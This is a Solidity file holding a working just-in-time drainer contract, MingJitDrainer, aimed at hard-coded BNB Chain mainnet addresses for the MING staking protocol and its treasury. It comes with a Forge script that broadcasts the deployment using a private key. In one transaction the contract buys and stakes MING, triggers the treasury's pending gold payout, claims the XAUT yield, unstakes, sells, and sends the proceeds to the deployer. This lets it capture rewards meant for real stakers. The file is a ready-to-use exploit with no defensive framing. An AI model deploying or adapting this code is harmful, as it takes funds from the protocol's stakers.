// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IERC20M {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IStakingM {
    function deposit(uint256 amount) external;
    function claimYield() external;
    function emergencyUnstake(uint256 amount) external returns (uint256 payout, uint256 penalty);
    function totalStaked() external view returns (uint256);
    function getStakeInfo(address user) external view returns (uint256 balance, uint256 pendingRewards, uint64 lastClaimAt, uint64 lastDepositAt, uint64 lastWithdrawAt);
    function getGlobalStats() external view returns (uint256 _totalStaked, uint256 _totalYieldDistributed, uint256 _accYieldPerShare);
}

interface ITreasuryM {
    function pushStakerGold() external;
    function stakerGoldHeld() external view returns (uint256);
}

interface IRouterM {
    function swapExactETHForTokensSupportingFeeOnTransferTokens(
        uint amountOutMin, address[] calldata path, address to, uint deadline
    ) external payable;
    function swapExactTokensForETHSupportingFeeOnTransferTokens(
        uint amountIn, uint amountOutMin, address[] calldata path, address to, uint deadline
    ) external;
}

interface VmM {
    function envUint(string calldata name) external view returns (uint256);
    function addr(uint256 privateKey) external pure returns (address);
    function deal(address who, uint256 newBalance) external;
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}

/// @notice Atomic JIT capture of MING Treasury staker gold in one deployment tx.
/// Constructor buys MING with msg.value, stakes, pushes pending gold, claims XAUT,
/// emergency-unstakes and sells MING back to WBNB, then sends XAUT + native BNB to msg.sender.
contract MingJitDrainer {
    address internal constant MING     = 0x35771285a60B2aA5d4f5AcB917cc019Ee1DF7777;
    address internal constant XAUT     = 0x21cAef8A43163Eea865baeE23b9C2E327696A3bf;
    address internal constant WBNB     = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
    address internal constant STAKING  = 0x9515533189751237D92A77068a61D1D100ABd966;
    address internal constant TREASURY = 0x427992090a24122Df5b77b5cC259804af7Ad8844;
    address internal constant ROUTER   = 0x10ED43C718714eb63d5aA57B78B54704E256024E;

    receive() external payable {}

    constructor() payable {
        require(msg.value > 0, "no BNB");
        address payable recipient = payable(msg.sender);

        address[] memory buyPath = new address[](2);
        buyPath[0] = WBNB;
        buyPath[1] = MING;
        IRouterM(ROUTER).swapExactETHForTokensSupportingFeeOnTransferTokens{value: msg.value}(
            0, buyPath, address(this), block.timestamp
        );

        uint256 mingBought = IERC20M(MING).balanceOf(address(this));
        require(mingBought > 0, "no MING");
        require(IERC20M(MING).approve(STAKING, type(uint256).max), "approve");
        IStakingM(STAKING).deposit(mingBought);
        (uint256 stakedMing,,,,) = IStakingM(STAKING).getStakeInfo(address(this));

        // Permissionless: push the Treasury's pending staker gold into Staking.
        ITreasuryM(TREASURY).pushStakerGold();
        IStakingM(STAKING).claimYield();
        uint256 xautGain = IERC20M(XAUT).balanceOf(address(this));

        // Exit immediately; 10% MING burn is the only penalty.
        IStakingM(STAKING).emergencyUnstake(stakedMing);
        uint256 mingLeft = IERC20M(MING).balanceOf(address(this));
        if (mingLeft > 0) {
            require(IERC20M(MING).approve(ROUTER, type(uint256).max), "approve router");
            address[] memory sellPath = new address[](2);
            sellPath[0] = MING;
            sellPath[1] = WBNB;
            IRouterM(ROUTER).swapExactTokensForETHSupportingFeeOnTransferTokens(
                mingLeft, 0, sellPath, address(this), block.timestamp
            );
        }

        if (xautGain > 0) require(IERC20M(XAUT).transfer(recipient, xautGain), "xaut transfer");
        (bool ok,) = recipient.call{value: address(this).balance}("");
        require(ok, "bnb transfer");
    }
}

/// @notice Forge broadcast script. Dry-run by default; broadcast only via submit.sh.
contract MingJitDrainScript {
    VmM internal constant vm = VmM(address(uint160(uint256(keccak256("hevm cheat code")))));
    uint256 internal constant BNB_IN = 0.003 ether;

    function run() external {
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address sender = vm.addr(pk);
        // Local simulation only; submit.sh preflights the real BNB balance.
        vm.deal(sender, 1 ether);
        vm.startBroadcast(pk);
        new MingJitDrainer{value: BNB_IN}();
        vm.stopBroadcast();
    }
}
